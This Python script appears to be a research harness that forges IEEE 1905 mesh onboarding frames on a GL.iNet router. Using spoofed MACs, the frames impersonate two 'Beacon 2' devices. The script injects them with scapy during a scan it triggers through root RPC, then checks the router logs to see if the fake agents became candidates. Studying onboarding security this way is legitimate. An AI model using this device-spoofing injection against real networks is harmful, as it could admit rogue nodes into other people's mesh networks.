"""Fire the module-built agent-scan VIE frames (hex-encoded ON-BOX, clean), for BOTH beacons,
   during a triggered scan. Wrap = OUI + I4(#vie) + build_vie(AGENT_SCAN, attrs).  Verdict on candidate."""
import os, sys, json, hashlib, time, threading
os.environ.setdefault("ProgramFiles", r"C:\Program Files")
np = r"C:\Program Files\Npcap\W64"
if np not in os.environ.get("PATH",""): os.environ["PATH"] = np + ";" + os.environ.get("PATH","")
sys.path.insert(0, os.getcwd())
from beryl_ssh import BerylSSH
import gl_router as G

b = BerylSSH()
def bsh(cmd, t=90):
    rc, out, err = b.run(cmd, timeout=t)
    return out if out.strip() else "(empty)"

# Build BOTH beacons' frames on Beryl, hex-encode in Lua, print "TAG <hex>" lines
BUILD = r"""
local i1905 = require 'gl.mesh.i1905'
local onbd  = require 'gl.mesh.onbd'
local crypt = require 'gl.mesh.crypt'
local utils = require 'gl.mesh.utils'
local OUI = utils.get_gl_mesh_oui()
local function hexb(s) local out = {} for i=1,#s do out[#out+1]=string.format('%02x', s:byte(i)) end return table.concat(out) end
local function fire(tag, mac)
  local fk = mac:gsub(':', '')
  local pk = crypt.gen_x25519_key()
  local attrs = string.char(onbd.DATA_TYPE_FACTORY_MAC) .. fk
             .. string.char(onbd.DATA_TYPE_PUBKEY) .. pk
             .. string.char(onbd.DATA_TYPE_MODEL) .. 'Beacon 2'
  local okv, vie = pcall(onbd.build_vie, onbd.OUI_TYPE_AGENT_SCAN, attrs)
  if not okv then print(tag .. ' VIEFAIL ' .. tostring(vie)) return end
  -- i1905 vendor-TLV value = OUI(3) + I4(GL msg type = OUI_TYPE_AGENT_SCAN) + gl_ie (dd..)
  local content = OUI .. string.pack('>I4', onbd.OUI_TYPE_AGENT_SCAN) .. vie
  local c = i1905.cmdu_new(i1905.CMDU_TYPE_AP_AUTOCONFIGURATION_SEARCH, 0x7B00)
  c:set_src(mac); c:set_dest('MAC_03'); c:set_fid(0); c:set_last_fragment(true)
  pcall(function() c:set_relay_mcast(false) end)
  pcall(function() c:add_tlv_mac(i1905.TLV_TYPE_AL_MAC_ADDRESS_TYPE, fk) end)
  pcall(function() c:add_tlv(i1905.TLV_TYPE_VENDOR_SPECIFIC, content) end)
  local okp, pkt = pcall(function() return c:pack() end)
  if okp and type(pkt)=='string' then print(tag .. ' ' .. hexb(pkt)) else print(tag .. ' PACKFAIL ' .. tostring(pkt)) end
end
fire('F193', 'MAC_17')
fire('F195', 'MAC_24')
print('BUILD_OK')
"""
rc, out, err = b.run("cat > /tmp/_fb.lua <<'FBEOF'\n%s\nFBEOF\n/usr/bin/eco /tmp/_fb.lua 2>&1; rm -f /tmp/_fb.lua" % BUILD, timeout=60)
lines = {}
for ln in out.splitlines():
    p = ln.split(' ', 1)
    if p[0] in ('F193','F195'): lines[p[0]] = p[1].strip()
print("F193 hex bytes:", len(lines.get('F193',''))//2, "F195 hex bytes:", len(lines.get('F195',''))//2)
if not lines.get('F193') or not lines.get('F195'):
    print(out[:600]); b.close(); print("FRAME BUILD INCOMPLETE"); raise SystemExit

from scapy.all import conf, Ether, Raw, sendp
IF = next((k for k in conf.ifaces if "3B1A51C4" in k.upper()), None)
MAC193, MAC195 = "MAC_17", "MAC_24"
FR = [ ("193", Ether(dst="MAC_03", src=MAC193, type=0x893a)/Raw(load=bytes.fromhex(lines['F193']))),
       ("195", Ether(dst="MAC_03", src=MAC195, type=0x893a)/Raw(load=bytes.fromhex(lines['F195']))) ]
print("frame193 L2=%d frame195 L2=%d" % (len(bytes(FR[0][1])), len(bytes(FR[1][1]))))

def rpc_call(m, p=None):
    G.login("root", os.environ.get("GLPW","__GLPW__"))
    ch = G.rpc("challenge", {"username":"root"})["result"]
    cr = G.sha256_crypt(os.environ.get("GLPW","__GLPW__"), ch["salt"])
    sid = G.rpc("login", {"username":"root","hash":hashlib.sha256(
        ("root:%s:%s"%(cr,ch["nonce"])).encode()).hexdigest()})["result"]["sid"]
    r = G.rpc("call",[sid,"mesh",m]+([p] if p is not None else []))
    return r.get("result", r.get("error"))

before = int(bsh("wc -l < /var/log/gl-mesh").strip() or 0)
stop={"run":True}; sent=0
def pump():
    global sent
    end=time.time()+50
    while stop["run"] and time.time()<end:
        for tag, fr in FR:
            try: sendp(fr, iface=IF, loop=0, verbose=False)
            except Exception: pass
        sent+=1; time.sleep(2.5)
p=threading.Thread(target=pump,daemon=True); p.start()
time.sleep(5)
print("trigger ->", json.dumps(rpc_call("trigger_onbd_scan",{}))[:60])
last=None
while p.is_alive():
    time.sleep(10)
    st=rpc_call("get_status",{}); st=st.get("status",st) if isinstance(st,dict) else {}
    ws=rpc_call("get_wps_status",{}); wl=ws.get("wpslist",[]) if isinstance(ws,dict) else []
    line="onbd=%s node_add=%s wps=%s"%(st.get("onbd_scan_status"),st.get("node_add_status"),
          sorted({(e.get("mac") if isinstance(e,dict) else e) for e in wl}))
    if line!=last: print("%s %s"%(time.strftime("%H:%M:%S"),line)); last=line
stop["run"]=False; p.join(timeout=5)
print("sent rounds:", sent)

print("== VERDICT (gl-mesh candidate lines since %d) ==" % before)
out = bsh("sed -n '%d,$p' /var/log/gl-mesh 2>/dev/null | grep -aE 'PRECONFIG|adding agent|agent scan|candidat|add nodes|invalid format|scan finished|vendor specific msg' | head -25" % (before+1), t=40)
print(out if out.strip() else "(no candidate/agent lines)")
# i1905d RX of the new frames
print("== i1905d RX ==")
print(bsh("grep -ah 'RX src' /var/log/i1905d.log 2>/dev/null | grep -aE '%s|%s' | tail -5" % (MAC193,MAC195), t=30))
ws = rpc_call("get_wps_status", {})
print("wpslist:", json.dumps(ws.get("wpslist",[]) if isinstance(ws,dict) else ws)[:300])
b.close()
print("DONE")


